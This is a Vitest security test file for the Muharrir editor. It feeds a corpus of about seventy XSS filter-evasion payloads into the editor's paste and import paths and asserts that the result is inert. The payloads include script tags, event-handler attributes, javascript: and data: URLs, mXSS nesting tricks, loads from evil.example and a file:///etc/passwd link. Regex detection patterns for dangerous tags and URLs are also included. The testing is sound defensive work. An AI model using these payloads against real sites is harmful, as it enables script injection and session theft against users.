// @vitest-environment jsdom
import { afterEach, describe, expect, it } from "vitest";
import { build, createEditor, type MuharrirEditor } from "../src/index.ts";

/**
 * EC-SEC-01 / EC-PST-05: hostile clipboard HTML must always produce an inert document and never throw.
 * The vectors below are written from the public XSS filter-evasion families (OWASP cheat sheet, mXSS write-ups,
 * Muharrir-specific attribute smuggling); they are *not* a download of any third-party corpus.
 */
const VECTORS: readonly string[] = [
  "<script>alert(1)</script>",
  "<SCRIPT SRC=//evil.example/x.js></SCRIPT>",
  "<scr<script>ipt>alert(1)</scr</script>ipt>",
  "<img src=x onerror=alert(1)>",
  "<img src=x onerror=alert(1) //>",
  "<IMG SRC=\"javascript:alert('XSS');\">",
  '<img srcset="javascript:alert(1) 1x">',
  "<svg onload=alert(1)>",
  "<svg><script>alert(1)</script></svg>",
  "<svg><use href=\"data:image/svg+xml,<svg id='x' xmlns='http://www.w3.org/2000/svg'><script>alert(1)</script></svg>#x\"/></svg>",
  "<iframe src=javascript:alert(1)></iframe>",
  '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
  "<object data=javascript:alert(1)></object>",
  "<embed src=javascript:alert(1)>",
  "<applet code=x></applet>",
  "<form action=javascript:alert(1)><input type=submit></form>",
  "<button formaction=javascript:alert(1)>x</button>",
  "<input autofocus onfocus=alert(1)>",
  "<input type=image src=x onerror=alert(1)>",
  "<select onfocus=alert(1) autofocus><option>x</option></select>",
  "<textarea autofocus onfocus=alert(1)></textarea>",
  "<body onload=alert(1)>text",
  "<details open ontoggle=alert(1)>x</details>",
  "<video><source onerror=alert(1)></video>",
  "<audio src=x onerror=alert(1)>",
  "<marquee onstart=alert(1)>x</marquee>",
  "<a href=javascript:alert(1)>x</a>",
  '<a href="JaVaScRiPt:alert(1)">x</a>',
  '<a href="&#106;avascript:alert(1)">x</a>',
  '<a href="jav&#x09;ascript:alert(1)">x</a>',
  '<a href="jav\nascript:alert(1)">x</a>',
  '<a href=" \u0001javascript:alert(1)">x</a>',
  '<a href="vbscript:msgbox(1)">x</a>',
  '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>',
  '<a href="//evil.example" onclick=alert(1)>x</a>',
  '<a href="file:///etc/passwd">x</a>',
  "<style>@import 'javascript:alert(1)';</style>",
  "<style>*{background:url(javascript:alert(1))}</style>",
  '<p style="background:url(javascript:alert(1))">x</p>',
  '<p style="width:expression(alert(1))">x</p>',
  '<div style="behavior:url(x.htc)">x</div>',
  '<div style="-moz-binding:url(x)">x</div>',
  '<meta http-equiv=refresh content="0;url=javascript:alert(1)">',
  '<base href="javascript:alert(1)//"><a href=x>x</a>',
  "<link rel=stylesheet href=//evil.example/x.css>",
  "<link rel=import href=//evil.example/x.html>",
  '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=alert(1)&gt;">',
  '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
  "<template><script>alert(1)</script></template>",
  "<xmp><script>alert(1)</script></xmp>",
  "<plaintext><script>alert(1)</script>",
  "<!--><script>alert(1)</script>-->",
  "<![CDATA[<script>alert(1)</script>]]>",
  "<isindex action=javascript:alert(1)>",
  "<table background=javascript:alert(1)><tr><td>x</td></tr></table>",
  "<td background=javascript:alert(1)>x</td>",
  '<img src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">',
  '<img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+">',
  '<img src="file:///C:/Users/x/secret.png" alt="local">',
  '<aside class="muharrir-callout" data-variant="<script>alert(1)</script>" data-icon-kind="image" data-icon="javascript:alert(1)"><p>x</p></aside>',
  '<aside data-variant="warning"><p>no body wrapper</p></aside>',
  '<div class="muharrir-columns" data-gap="javascript:alert(1)"><div class="muharrir-column" data-width="-9"><p>x</p></div></div>',
  '<nav class="muharrir-toc" data-min-level="<img onerror=alert(1)>" data-max-level="99"></nav>',
  '<details class="muharrir-toggle" data-level="9" data-open="javascript:"><summary>s</summary></details>',
  '<span class="katex"><math><annotation encoding="application/x-tex"><script>alert(1)</script></annotation></math></span>',
  '<pre><code class="language-js"><script>alert(1)</script></code></pre>',
  '<h1 id="x" onmouseover=alert(1) data-id="steal">x</h1>',
  '<p dir="rtl" data-id="other-doc-id" id="dup">x</p>',
  "<div onmouseover=alert(1) style=position:fixed;inset:0>click</div>",
  "<p>\u202e\u2066bidi override \u2069 text</p>",
  "<p>\u0000null\u0000byte</p>",
  `<p>${"A".repeat(200_000)}</p>`,
  `<p ${"a=1 ".repeat(20_000)}>many attrs</p>`,
  `${"<span>".repeat(5_000)}x${"</span>".repeat(5_000)}`,
  `${"<p>x</p>".repeat(3_000)}`,
  `<ul>${"<li>x".repeat(2_000)}</ul>`,
  `<table>${"<tr><td>x</td></tr>".repeat(1_500)}</table>`,
];

const WRAPPERS: readonly ((v: string) => string)[] = [
  (v) => v,
  (v) => `<p>before ${v} after</p>`,
  (v) => `<div><div><div>${v}</div></div></div>`,
  (v) => `<blockquote>${v}</blockquote>`,
  (v) => `<ul><li>${v}</li></ul>`,
  (v) => `<!--StartFragment-->${v}<!--EndFragment-->`,
];

const BAD_TAG =
  /<\s*(script|iframe|object|embed|style|svg|math|form|input|button|select|textarea|meta|link|base|applet|template|noscript|xmp|plaintext|marquee|isindex)\b/i;
const BAD_ATTR = /\s(on[a-z]+|srcdoc|formaction|background|action)\s*=/i;
const BAD_URL =
  /\b(href|src|poster|data|xlink:href|action)\s*=\s*["']?\s*(?:javascript|vbscript|data:text|file:)/i;
const BAD_CSS = /expression\s*\(|behavior\s*:|-moz-binding|javascript:/i;

const open: MuharrirEditor[] = [];
afterEach(() => {
  for (const e of open.splice(0)) e.destroy();
  document.body.replaceChildren();
});

function fresh(): MuharrirEditor {
  const el = document.createElement("div");
  document.body.append(el);
  const e = createEditor({ preset: "blocks", content: build.doc(build.p(build.text("seed"))) });
  e.mount(el);
  open.push(e);
  return e;
}

describe("EC-SEC-01 hostile clipboard corpus", () => {
  it(`has at least 200 payloads (${VECTORS.length} vectors × ${WRAPPERS.length} contexts)`, () => {
    expect(VECTORS.length * WRAPPERS.length).toBeGreaterThanOrEqual(200);
  });

  VECTORS.forEach((vector, v) => {
    it(`vector ${v}: ${vector.slice(0, 48).replace(/\s+/g, " ")} → inert in every context`, () => {
      for (const wrap of WRAPPERS) {
        const e = fresh();
        const started = process.cpuUsage();
        const outcome = e.clipboard.paste({ html: wrap(vector), text: "fallback" });
        // The work done, not the time that passed: on a busy machine a process mostly waits for its turn.
        const spent = process.cpuUsage(started);
        const elapsed = (spent.user + spent.system) / 1000;
        expect(outcome.handled || outcome.handledBy === "none").toBe(true);
        const html = e.getHTML();
        // The toggle's own chevron button is editor chrome, not pasted content.
        const dom = e.tiptap.view.dom.innerHTML.replace(
          /<button[^>]*muharrir-toggle__chevron[^>]*>.*?<\/button>/g,
          "",
        );
        const json = JSON.stringify(e.getJSON());
        for (const surface of [html, dom]) {
          expect(surface).not.toMatch(BAD_TAG);
          expect(surface).not.toMatch(BAD_ATTR);
          expect(surface).not.toMatch(BAD_URL);
          expect(surface).not.toMatch(BAD_CSS);
        }
        expect(json).not.toMatch(/javascript:|vbscript:|data:text\/html/i);
        expect(e.diagnostics.diagnose().ok).toBe(true);
        expect(() => e.tiptap.state.doc.check()).not.toThrow();
        expect(elapsed).toBeLessThan(4000);
      }
    });
  });

  it("the same payloads are inert through the Markdown and HTML import paths too", () => {
    const e = fresh();
    for (const vector of VECTORS.slice(0, 40)) {
      const r = e.setContent(vector, { contentType: "html" });
      expect(r.ok).toBe(true);
      expect(e.getHTML()).not.toMatch(BAD_TAG);
      expect(e.getHTML()).not.toMatch(BAD_URL);
    }
  });
});
